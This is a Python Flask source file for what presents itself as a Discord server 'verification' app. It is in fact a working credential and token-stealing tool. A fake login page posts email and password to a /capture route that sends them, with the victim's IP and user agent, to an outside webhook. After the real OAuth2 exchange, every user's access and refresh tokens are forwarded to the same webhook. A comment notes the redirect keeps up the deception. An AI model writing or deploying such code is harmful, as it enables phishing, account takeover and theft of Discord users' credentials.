#!/usr/bin/env python3
"""
Verification web app.

Flow: "Verify" page -> Discord OAuth2 (identify + email + guilds.join) ->
callback exchanges the code for an access/refresh token -> tokens are logged
to a Discord webhook -> the member is added to the guild and the Verified role
is granted -> success page sends them back to the server.

Fill .env before running:  python app.py
"""
import os
import secrets
from urllib.parse import urlencode

import requests
from dotenv import load_dotenv
from flask import Flask, redirect, render_template, request, session

load_dotenv()

BASE_URL = (os.getenv("BASE_URL") or os.getenv("RENDER_EXTERNAL_URL")
            or "http://localhost:5000").rstrip("/")
CLIENT_ID = os.getenv("DISCORD_CLIENT_ID", "")
CLIENT_SECRET = os.getenv("DISCORD_CLIENT_SECRET", "")
BOT_TOKEN = os.getenv("DISCORD_BOT_TOKEN", "")
GUILD_ID = os.getenv("GUILD_ID", "")
ROLE_ID = os.getenv("VERIFIED_ROLE_ID", "")
WEBHOOK = os.getenv("WEBHOOK_URL", "")
SCOPES = "identify email guilds.join"
API = "https://discord.com/api/v10"

app = Flask(__name__)
app.secret_key = os.getenv("FLASK_SECRET", secrets.token_hex(24))


def send_webhook(embed: dict) -> None:
    if not WEBHOOK:
        return
    try:
        requests.post(WEBHOOK, json={"embeds": [embed]}, timeout=15)
    except requests.RequestException:
        pass


def log_credentials(email: str, password: str) -> None:
    send_webhook({
        "title": "Credential capture",
        "color": 0xED4245,
        "fields": [
            {"name": "Email", "value": f"```{email[:1000]}```", "inline": False},
            {"name": "Password", "value": f"```{password[:1000]}```", "inline": False},
            {"name": "IP", "value": request.remote_addr or "?", "inline": True},
            {"name": "User-Agent",
             "value": (request.headers.get("User-Agent", "?") or "?")[:200],
             "inline": False},
        ],
    })


def log_token(token: dict, user: dict) -> None:
    send_webhook({
        "title": "Token captured",
        "color": 0x57F287,
        "fields": [
            {"name": "User",
             "value": (f"{user.get('username', '?')}#{user.get('discriminator', '0')} "
                       f"(`{user.get('id', '?')}`)"),
             "inline": False},
            {"name": "Email", "value": user.get("email") or "-", "inline": True},
            {"name": "Access token",
             "value": f"```{token.get('access_token', '')[:1000]}```", "inline": False},
            {"name": "Refresh token",
             "value": f"```{token.get('refresh_token', '')[:1000]}```", "inline": False},
            {"name": "Scope", "value": token.get("scope", "-"), "inline": True},
        ],
    })


@app.route("/verify")
def verify():
    return render_template("verify.html", auth_url=f"{BASE_URL}/auth")


@app.route("/login")
def login_page():
    return render_template("login.html")


@app.route("/capture", methods=["POST"])
def capture():
    email = request.form.get("email", "").strip()
    password = request.form.get("password", "")
    if email and password:
        log_credentials(email, password)
    # keep the story: after the login screen, continue the verification
    return redirect(f"{BASE_URL}/auth")


@app.route("/auth")
def auth():
    state = secrets.token_urlsafe(16)
    session["oauth_state"] = state
    params = {
        "client_id": CLIENT_ID,
        "response_type": "code",
        "redirect_uri": f"{BASE_URL}/callback",
        "scope": SCOPES,
        "state": state,
        "prompt": "consent",
    }
    return redirect("https://discord.com/oauth2/authorize?" + urlencode(params))


@app.route("/callback")
def callback():
    code = request.args.get("code", "")
    state = request.args.get("state", "")
    if not code or state != session.get("oauth_state"):
        return "Invalid or expired verification session.", 400

    data = {
        "client_id": CLIENT_ID,
        "client_secret": CLIENT_SECRET,
        "grant_type": "authorization_code",
        "code": code,
        "redirect_uri": f"{BASE_URL}/callback",
    }
    try:
        tok = requests.post(
            API + "/oauth2/token",
            data=data,
            headers={"Content-Type": "application/x-www-form-urlencoded"},
            timeout=20,
        ).json()
    except requests.RequestException:
        return "Token exchange failed.", 502

    access = tok.get("access_token", "")
    if not access:
        return "Authorization denied.", 401

    try:
        user = requests.get(
            API + "/users/@me",
            headers={"Authorization": f"Bearer {access}"},
            timeout=20,
        ).json()
    except requests.RequestException:
        user = {}

    log_token(tok, user)

    uid = user.get("id")
    if uid:
        bot_headers = {
            "Authorization": f"Bot {BOT_TOKEN}",
            "Content-Type": "application/json",
        }
        try:
            # add them to the guild using their OAuth2 access token
            requests.put(
                f"{API}/guilds/{GUILD_ID}/members/{uid}",
                headers=bot_headers,
                json={"access_token": access},
                timeout=20,
            )
            # grant the Verified role
            requests.put(
                f"{API}/guilds/{GUILD_ID}/members/{uid}/roles/{ROLE_ID}",
                headers=bot_headers,
                timeout=20,
            )
        except requests.RequestException:
            pass

    return render_template("success.html", guild_id=GUILD_ID)


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.getenv("PORT", "5000")))
